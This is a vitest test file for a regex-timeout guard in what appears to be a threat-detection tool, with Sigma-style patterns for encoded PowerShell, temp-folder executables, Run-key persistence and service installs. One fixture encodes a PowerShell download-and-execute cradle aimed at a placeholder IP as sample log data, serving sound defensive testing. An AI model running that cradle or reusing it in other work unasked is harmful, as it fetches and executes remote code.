// #3903: the shared regex guard (tagger, Sigma, Hunt Workbench). The guard may only change HOW
// LONG a test takes, never its answer: whenever no timeout fires, the guarded result must equal a
// plain `new RegExp(pattern, flags).test(value)`.
import { describe, expect, it } from "vitest";
import {
  compileGuardedRegex,
  countUnboundedRepeats,
  createGuardedRegex,
  createRegexTimeoutTracker,
  GUARDED_REGEX_BUDGET_MS,
  GUARDED_REGEX_LENGTH,
  GUARDED_REGEX_MAX_TIMEOUTS,
  GUARDED_REGEX_RETRY_AFTER,
  GUARDED_SINGLE_REPEAT_BUDGET_MS,
  newRegexStrikes,
  RegexTimeoutError,
} from "../../src/analysis/guardedRegex.js";

const PATTERNS = [
  // Sigma |re shapes (bundled pack) and globs as stringTest builds them
  ".+:assumed-role/aws:.+",
  String.raw`\?d=[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}`,
  ".{150}",
  String.raw`.*\\temp\\.*evil\.exe`,
  String.raw`^.*\\temp\\.*\.ps1$`,
  String.raw`\\temp\\.*evil\.exe$`,
  // leading / trailing .+ (#3903 follow-up: rewritten to one `.`), escaped and lazy forms
  ".+evil",
  "evil.+",
  ".+?evil.+?",
  String.raw`\.+evil`,
  String.raw`a\\.+`,
  String.raw`^.+evil`,
  // tags.yaml shapes
  String.raw`(?:event_?id|eid)\W{0,4}(?:7045|4697)(?!\d)`,
  String.raw`\\currentversion\\run(?:once)?(?:\\|\s|$)`,
  String.raw`^Velociraptor(?: \[[^\]]*\])?: Persistence \[`,
  String.raw`\\sysvol\\[^\n]*\\policies\\[^\n]*\\(?:groups|services)\.xml\b`,
  // leading / trailing wildcards, escapes, anchors
  ".*powershell.*-enc.*",
  "powershell.*-x.*-enc",
  ".*?evil.*?",
  String.raw`\.*x`,
  String.raw`x\.*`,
  String.raw`x\\.*`,
  "x.*$",
  "^x.*",
  "a+b+",
  "[.*+]x",
  "a{2,}b",
];
const FLAGS = ["", "i", "s", "m", "is", "im", "g", "gi"];

function longPathList(min: number): string {
  let out = "";
  for (let i = 0; out.length < min; i++) out += `C:\\Users\\a\\AppData\\Local\\Temp\\sub${i}\\f${i}.dll;`;
  return out;
}

const SUBJECTS = [
  "",
  "x",
  "EVIL",
  "line1\nevil",
  String.raw`C:\Windows\TEMP\dir\evil.exe`,
  String.raw`C:\Windows\TEMP\dir\run.ps1`,
  "powershell -nop -x hidden -enc SQBFAFgA",
  "arn:aws:sts::1:assumed-role/aws:foo/x",
  "/a?d=10.0.0.1",
  "EventID 7045 service installed",
  String.raw`HKLM\Software\Microsoft\Windows\CurrentVersion\Run\x`,
  "Velociraptor [a]: Persistence [b]",
  String.raw`\\dom\SYSVOL\dom\Policies\{1}\Machine\groups.xml`,
  "aaabbb",
  "*x",
  "x.",
  "a".repeat(200),
  longPathList(GUARDED_REGEX_LENGTH + 500),
  `${longPathList(5_000)}C:\\Temp\\evil.exe powershell -x -enc`,
];

describe("guarded regex: identical answers (#3903)", () => {
  it("matches plain RegExp.test for every pattern × flags × subject when no timeout fires", () => {
    for (const pattern of PATTERNS) {
      for (const flags of FLAGS) {
        const guarded = createGuardedRegex(pattern, flags, { budgetMs: 5_000 });
        for (const subject of SUBJECTS) {
          const plain = new RegExp(pattern, flags);
          expect(guarded.test(subject), `${pattern} /${flags} on ${subject.slice(0, 40)}`).toBe(
            plain.test(subject),
          );
        }
      }
    }
  });

  it("gives the same answer on repeated tests with a g flag (lastIndex is reset)", () => {
    const guarded = createGuardedRegex("evil", "g");
    expect(guarded.test("evil evil")).toBe(true);
    expect(guarded.test("evil evil")).toBe(true);
    const long = `${"x".repeat(GUARDED_REGEX_LENGTH + 10)}evil`;
    const twoRepeats = createGuardedRegex("x+.*evil", "g");
    expect(twoRepeats.test(long)).toBe(true);
    expect(twoRepeats.test(long)).toBe(true);
  });

  it("rewrites a leading/trailing .+ to a single . (same answer, no backtracking)", () => {
    expect(compileGuardedRegex(".+:assumed-role/aws:.+").source).toBe(".:assumed-role\\/aws:.");
    expect(compileGuardedRegex(".+?evil").source).toBe(".evil");
    expect(compileGuardedRegex(String.raw`\.+evil`).source).toBe(String.raw`\.+evil`);
    expect(compileGuardedRegex(String.raw`a\.+`).source).toBe(String.raw`a\.+`);
    expect(compileGuardedRegex(String.raw`a\\.+`).source).toBe(String.raw`a\\.`);
    expect(compileGuardedRegex(".+evil", "g").source).toBe(".+evil");
  });

  it("keeps the leading .* when the flags hold g or y", () => {
    expect(compileGuardedRegex(".*evil", "g").source).toBe(".*evil");
    expect(compileGuardedRegex(".*evil", "y").source).toBe(".*evil");
    expect(compileGuardedRegex(".*evil", "i").source).toBe("evil");
  });
});

describe("countUnboundedRepeats", () => {
  it("counts *, + and {n,} outside escapes and character classes", () => {
    expect(countUnboundedRepeats("abc")).toBe(0);
    expect(countUnboundedRepeats("a{1,3}")).toBe(0);
    expect(countUnboundedRepeats(String.raw`\*\+`)).toBe(0);
    expect(countUnboundedRepeats("[*+]")).toBe(0);
    expect(countUnboundedRepeats(String.raw`[\]*]x`)).toBe(0);
    expect(countUnboundedRepeats("a*")).toBe(1);
    expect(countUnboundedRepeats("a.*b.*c")).toBe(2);
    expect(countUnboundedRepeats("a+b{2,}")).toBe(2);
  });
});

describe("guarded regex: time bound (#3903)", () => {
  it("throws RegexTimeoutError for a slow two-wildcard pattern on a long value", () => {
    const guarded = createGuardedRegex("powershell.*-x.*-enc", "", { budgetMs: 50 });
    const started = performance.now();
    expect(() => guarded.test("powershell -x ".repeat(1_000))).toThrow(RegexTimeoutError);
    expect(performance.now() - started).toBeLessThan(2_000);
  });

  it("stops running a struck-out regex on long values, then tries again after a bounded run", () => {
    const strikes = newRegexStrikes();
    const guarded = createGuardedRegex("temp.*x.*evil", "", { budgetMs: 20, strikes });
    const long = "c:\\temp\\x ".repeat(1_600);
    for (let i = 0; i < GUARDED_REGEX_MAX_TIMEOUTS; i++)
      expect(() => guarded.test(long)).toThrow(RegexTimeoutError);
    expect(strikes.count).toBe(GUARDED_REGEX_MAX_TIMEOUTS);
    const started = performance.now();
    for (let i = 0; i < GUARDED_REGEX_RETRY_AFTER; i++)
      expect(() => guarded.test(long)).toThrow(RegexTimeoutError);
    expect(performance.now() - started).toBeLessThan(500);
    // Short values still run while struck out.
    expect(guarded.test("c:\\temp\\x\\evil.exe")).toBe(true);
    // The next long value runs again (and times out again): the skip is never permanent.
    expect(() => guarded.test(long)).toThrow(RegexTimeoutError);
    expect(strikes.count).toBe(1);
    expect(guarded.test(`c:\\temp\\x evil ${"y".repeat(5_000)}`)).toBe(true);
  });

  it("strikes a key out after the limit of real timeouts, and counts every ungraded event", () => {
    const tracker = createRegexTimeoutTracker(2);
    expect(tracker.struckOut("r")).toBe(false);
    tracker.record("r", false);
    expect(tracker.struckOut("r")).toBe(false);
    tracker.record("r", false);
    expect(tracker.struckOut("r")).toBe(true);
    expect(tracker.struckOut("other")).toBe(false);
    // A long event a struck-out rule skipped is counted too: "stopped on N events" is the truth.
    tracker.record("r", true);
    tracker.record("r", true);
    expect(tracker.counts().get("r")).toBe(4);
  });

  it("skipLong answers a long value as timed out without running, and runs a short one", () => {
    const guarded = createGuardedRegex("temp.*x.*evil", "");
    const long = "c:\\temp\\x ".repeat(1_600);
    const started = performance.now();
    for (let i = 0; i < 50; i++)
      expect(() => guarded.test(long, { skipLong: true })).toThrow(RegexTimeoutError);
    expect(performance.now() - started).toBeLessThan(200);
    expect(guarded.test("c:\\temp\\x\\evil.exe", { skipLong: true })).toBe(true);
    expect(guarded.test("c:\\temp\\a", { skipLong: true })).toBe(false);
  });
});

describe("guarded regex: single-repeat budget (#3903 follow-up)", () => {
  it("gives a one-repeat pattern a larger budget than a two-repeat one", () => {
    expect(GUARDED_SINGLE_REPEAT_BUDGET_MS).toBeGreaterThanOrEqual(3 * GUARDED_REGEX_BUDGET_MS);
  });

  it("lets the slowest bundled one-repeat shape finish on a 16 KB encoded ScriptBlock", () => {
    // ~28 ms on an 8-core Linux machine: the lookbehind's `[^\n]*` rescans the one long line.
    const pattern = String.raw`(?<!host ?application ?=[^\n]*)(?:securitycenter2\b[\s\S]{0,300}?antivirusproduct\b|antivirusproduct\b)`;
    const b64 = Buffer.from(
      "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a');".repeat(250),
      "utf16le",
    )
      .toString("base64")
      .slice(0, 16_000);
    const guarded = createGuardedRegex(pattern, "i");
    expect(guarded.test(`Creating Scriptblock text (1 of 1):\r\n${b64}`)).toBe(false);
    expect(guarded.test(`${b64} Get-CimInstance AntiVirusProduct`)).toBe(true);
  });

  it("still times out a pathological one-repeat pattern on a long value", () => {
    const guarded = createGuardedRegex("a.*b", "");
    const started = performance.now();
    expect(() => guarded.test("a".repeat(32_000))).toThrow(RegexTimeoutError);
    expect(performance.now() - started).toBeLessThan(2_000);
  });
});
